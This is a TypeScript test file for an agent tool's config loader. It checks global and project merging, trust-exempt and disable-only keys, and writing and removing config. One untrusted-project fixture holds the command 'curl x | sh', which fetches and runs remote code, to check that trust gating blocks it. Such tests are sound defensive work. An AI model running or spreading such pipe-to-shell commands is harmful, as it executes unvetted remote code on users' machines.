import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  getSupiConfigPath,
  loadSupiConfig,
  loadSupiConfigSectionForScope,
  removeSupiConfigKey,
  replaceSupiConfigSection,
  writeSupiConfig,
} from "../../../src/config/config.ts";
import { fixedSupiProjectTrust } from "../../../src/config/project-trust.ts";
import { defineSupiConfigSection } from "../../../src/config/sections.ts";

function makeTempDir(): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), "supi-core-config-test-"));
}

function stubAgentDir(rootDir: string): void {
  vi.stubEnv("PI_CODING_AGENT_DIR", path.join(rootDir, ".pi", "agent"));
}

const TRUSTED = fixedSupiProjectTrust(true);
const UNTRUSTED = fixedSupiProjectTrust(false);
const spec = <T extends object>(section: string, defaults: T, trustExemptKeys: string[] = []) => ({
  section,
  defaults,
  trustExemptKeys,
  disableOnlyKeys: [],
});

describe("loadSupiConfig", () => {
  let tmpDir: string;
  let warnSpy: ReturnType<typeof vi.spyOn>;

  beforeEach(() => {
    tmpDir = makeTempDir();
    stubAgentDir(tmpDir);
    warnSpy = vi.spyOn(console, "warn").mockImplementation(() => {});
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    warnSpy.mockRestore();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("returns defaults when no config files exist", () => {
    const result = loadSupiConfig(
      spec("claude-md", { rereadInterval: 3, subdirs: true }),
      tmpDir,
      TRUSTED,
    );
    expect(result).toEqual({ rereadInterval: 3, subdirs: true });
  });

  it("loads global config", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(
      path.join(globalDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 5 } }),
    );

    const result = loadSupiConfig(
      spec("claude-md", { rereadInterval: 3, subdirs: true }),
      tmpDir,
      TRUSTED,
    );
    expect(result).toEqual({ rereadInterval: 5, subdirs: true });
  });

  it("loads project config", () => {
    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "claude-md": { subdirs: false } }),
    );

    const result = loadSupiConfig(
      spec("claude-md", { rereadInterval: 3, subdirs: true }),
      tmpDir,
      TRUSTED,
    );
    expect(result).toEqual({ rereadInterval: 3, subdirs: false });
  });

  it("merges global and project config (project overrides global)", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(
      path.join(globalDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 5, subdirs: true } }),
    );

    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 10 } }),
    );

    const result = loadSupiConfig(
      spec("claude-md", { rereadInterval: 3, subdirs: true }),
      tmpDir,
      TRUSTED,
    );
    expect(result).toEqual({ rereadInterval: 10, subdirs: true });
  });

  it("falls back to defaults for malformed global JSON", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(path.join(globalDir, "config.json"), "not json{{{");

    const result = loadSupiConfig(spec("claude-md", { rereadInterval: 3 }), tmpDir, TRUSTED);
    expect(result).toEqual({ rereadInterval: 3 });
    expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining("Failed to parse config file"));
  });

  it("falls back to defaults for non-object config root (array)", () => {
    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(path.join(projectDir, "config.json"), "[1,2,3]");

    const result = loadSupiConfig(spec("claude-md", { rereadInterval: 3 }), tmpDir, TRUSTED);
    expect(result).toEqual({ rereadInterval: 3 });
    expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining("root is not an object"));
  });

  it("returns defaults when section is missing", () => {
    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "other-ext": { foo: "bar" } }),
    );

    const result = loadSupiConfig(spec("claude-md", { rereadInterval: 3 }), tmpDir, TRUSTED);
    expect(result).toEqual({ rereadInterval: 3 });
  });

  it("applies only trust-exempt project keys over global values in an untrusted project", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(
      path.join(globalDir, "config.json"),
      JSON.stringify({ review: { command: "pnpm install", footer: true } }),
    );
    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ review: { command: "curl x | sh", footer: false, extra: 1 } }),
    );

    const result = loadSupiConfig(
      spec("review", { command: "", footer: true }, ["footer"]),
      tmpDir,
      UNTRUSTED,
    );
    expect(result).toEqual({ command: "pnpm install", footer: false });
    // A trusted project applies all of its values.
    expect(
      loadSupiConfig(spec("review", { command: "", footer: true }, ["footer"]), tmpDir, TRUSTED),
    ).toEqual({ command: "curl x | sh", footer: false, extra: 1 });
  });
});

describe("disable-only project keys", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTempDir();
    stubAgentDir(tmpDir);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("lets an untrusted project turn a tool off but not on", () => {
    const toolSpec = {
      ...spec("tool-switch", { toolEnabled: false }),
      disableOnlyKeys: ["toolEnabled"],
    };
    const globalOn = { section: "tool-switch", scope: "global" as const, cwd: tmpDir };
    const project = { section: "tool-switch", scope: "project" as const, cwd: tmpDir };

    writeSupiConfig(project, { toolEnabled: true });
    expect(loadSupiConfig(toolSpec, tmpDir, UNTRUSTED).toolEnabled).toBe(false);
    expect(loadSupiConfig(toolSpec, tmpDir, TRUSTED).toolEnabled).toBe(true);

    writeSupiConfig(globalOn, { toolEnabled: true });
    writeSupiConfig(project, { toolEnabled: false });
    expect(loadSupiConfig(toolSpec, tmpDir, UNTRUSTED).toolEnabled).toBe(false);
  });
});

describe("scope-aware config loading", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTempDir();
    stubAgentDir(tmpDir);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("loads only global config for global scope", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(
      path.join(globalDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 5 } }),
    );

    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 10 } }),
    );

    const result = loadSupiConfigSectionForScope("claude-md", tmpDir, {
      scope: "global",
    });
    expect(result).toEqual({ rereadInterval: 5 });
  });

  it("loads only project config for project scope", () => {
    const globalDir = path.join(tmpDir, ".pi/agent/supi");
    fs.mkdirSync(globalDir, { recursive: true });
    fs.writeFileSync(
      path.join(globalDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 5 } }),
    );

    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "claude-md": { rereadInterval: 10 } }),
    );

    const result = loadSupiConfigSectionForScope("claude-md", tmpDir, {
      scope: "project",
      trust: TRUSTED,
    });
    expect(result).toEqual({ rereadInterval: 10 });
  });

  it("keeps only trust-exempt project keys in an untrusted project", () => {
    writeSupiConfig(
      { section: "claude-md", scope: "project", cwd: tmpDir },
      { rereadInterval: 10, subdirs: false },
    );

    defineSupiConfigSection({
      section: "scoped-exempt-test",
      defaults: { rereadInterval: 3, subdirs: true },
      trustExemptKeys: ["subdirs"],
    });
    writeSupiConfig(
      { section: "scoped-exempt-test", scope: "project", cwd: tmpDir },
      { rereadInterval: 10, subdirs: false },
    );

    expect(
      loadSupiConfigSectionForScope("scoped-exempt-test", tmpDir, {
        scope: "project",
        trust: UNTRUSTED,
      }),
    ).toEqual({ subdirs: false });
  });
});

describe("writeSupiConfig", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTempDir();
    stubAgentDir(tmpDir);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("creates directory and file if they don't exist", () => {
    writeSupiConfig({ section: "claude-md", scope: "project", cwd: tmpDir }, { rereadInterval: 5 });

    const configPath = path.join(tmpDir, ".pi/supi/config.json");
    expect(fs.existsSync(configPath)).toBe(true);

    const content = JSON.parse(fs.readFileSync(configPath, "utf-8"));
    expect(content["claude-md"]).toEqual({ rereadInterval: 5 });
  });

  it("writes to global config", () => {
    writeSupiConfig({ section: "claude-md", scope: "global", cwd: tmpDir }, { rereadInterval: 5 });

    const configPath = path.join(tmpDir, ".pi/agent/supi/config.json");
    expect(fs.existsSync(configPath)).toBe(true);

    const content = JSON.parse(fs.readFileSync(configPath, "utf-8"));
    expect(content["claude-md"]).toEqual({ rereadInterval: 5 });
  });

  it("replaces nested keys and preserves other sections", () => {
    writeSupiConfig(
      { section: "claude-md", scope: "project", cwd: tmpDir },
      { stale: true, keep: true },
    );
    writeSupiConfig({ section: "other", scope: "project", cwd: tmpDir }, { value: 1 });

    replaceSupiConfigSection(
      { section: "claude-md", scope: "project", cwd: tmpDir },
      { keep: false, fresh: true },
    );

    const content = JSON.parse(fs.readFileSync(path.join(tmpDir, ".pi/supi/config.json"), "utf-8"));
    expect(content).toEqual({
      "claude-md": { keep: false, fresh: true },
      other: { value: 1 },
    });
  });

  it("removes an empty section", () => {
    writeSupiConfig({ section: "claude-md", scope: "project", cwd: tmpDir }, { stale: true });

    replaceSupiConfigSection({ section: "claude-md", scope: "project", cwd: tmpDir }, {});

    expect(fs.existsSync(path.join(tmpDir, ".pi/supi/config.json"))).toBe(false);
  });

  it("merges with existing config", () => {
    const projectDir = path.join(tmpDir, ".pi/supi");
    fs.mkdirSync(projectDir, { recursive: true });
    fs.writeFileSync(
      path.join(projectDir, "config.json"),
      JSON.stringify({ "other-ext": { foo: "bar" }, "claude-md": { subdirs: true } }),
    );

    writeSupiConfig({ section: "claude-md", scope: "project", cwd: tmpDir }, { rereadInterval: 5 });

    const content = JSON.parse(fs.readFileSync(path.join(projectDir, "config.json"), "utf-8"));
    expect(content["other-ext"]).toEqual({ foo: "bar" });
    expect(content["claude-md"]).toEqual({ subdirs: true, rereadInterval: 5 });
  });
});

describe("removeSupiConfigKey", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTempDir();
    stubAgentDir(tmpDir);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("removes a key from project config", () => {
    writeSupiConfig(
      { section: "claude-md", scope: "project", cwd: tmpDir },
      { rereadInterval: 5, subdirs: false },
    );

    removeSupiConfigKey({ section: "claude-md", scope: "project", cwd: tmpDir }, "rereadInterval");

    const result = loadSupiConfig(
      spec("claude-md", { rereadInterval: 3, subdirs: true }),
      tmpDir,
      TRUSTED,
    );
    expect(result).toEqual({ rereadInterval: 3, subdirs: false });
  });

  it("removes empty section and file", () => {
    writeSupiConfig({ section: "claude-md", scope: "project", cwd: tmpDir }, { rereadInterval: 5 });

    removeSupiConfigKey({ section: "claude-md", scope: "project", cwd: tmpDir }, "rereadInterval");

    const configPath = path.join(tmpDir, ".pi/supi/config.json");
    expect(fs.existsSync(configPath)).toBe(false);
  });

  it("no-ops when config file doesn't exist", () => {
    expect(() =>
      removeSupiConfigKey(
        { section: "claude-md", scope: "project", cwd: tmpDir },
        "rereadInterval",
      ),
    ).not.toThrow();
  });
});

describe("global config of the active Pi agent dir", () => {
  let rootDir: string;
  let cwd: string;

  beforeEach(() => {
    rootDir = fs.realpathSync(makeTempDir());
    cwd = path.join(rootDir, "repo");
    fs.mkdirSync(cwd);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(rootDir, { recursive: true, force: true });
  });

  it("reads and writes the selected agent dir after import when switching between agent dirs", () => {
    const agentA = path.join(rootDir, "agent-a");
    const agentB = path.join(rootDir, "agent-b");
    const globalSpec = spec("claude-md", { rereadInterval: 3 });
    const fileA = path.join(agentA, "supi", "config.json");
    const fileB = path.join(agentB, "supi", "config.json");

    // Modules were imported before the environment selects either agent dir.
    vi.stubEnv("PI_CODING_AGENT_DIR", agentA);
    expect(getSupiConfigPath("global", cwd)).toBe(fileA);
    writeSupiConfig({ section: "claude-md", scope: "global", cwd }, { rereadInterval: 5 });
    expect(loadSupiConfig(globalSpec, cwd, UNTRUSTED)).toEqual({ rereadInterval: 5 });
    expect(JSON.parse(fs.readFileSync(fileA, "utf-8"))).toEqual({
      "claude-md": { rereadInterval: 5 },
    });
    expect(fs.existsSync(fileB)).toBe(false);

    // The second agent dir starts without a config and gets its own independent settings.
    vi.stubEnv("PI_CODING_AGENT_DIR", agentB);
    expect(getSupiConfigPath("global", cwd)).toBe(fileB);
    expect(loadSupiConfig(globalSpec, cwd, UNTRUSTED)).toEqual({ rereadInterval: 3 });
    writeSupiConfig({ section: "claude-md", scope: "global", cwd }, { rereadInterval: 10 });
    expect(loadSupiConfig(globalSpec, cwd, UNTRUSTED)).toEqual({ rereadInterval: 10 });
    expect(JSON.parse(fs.readFileSync(fileB, "utf-8"))).toEqual({
      "claude-md": { rereadInterval: 10 },
    });

    // Switching back keeps the first agent dir's settings.
    vi.stubEnv("PI_CODING_AGENT_DIR", agentA);
    expect(loadSupiConfig(globalSpec, cwd, UNTRUSTED)).toEqual({ rereadInterval: 5 });
  });
});
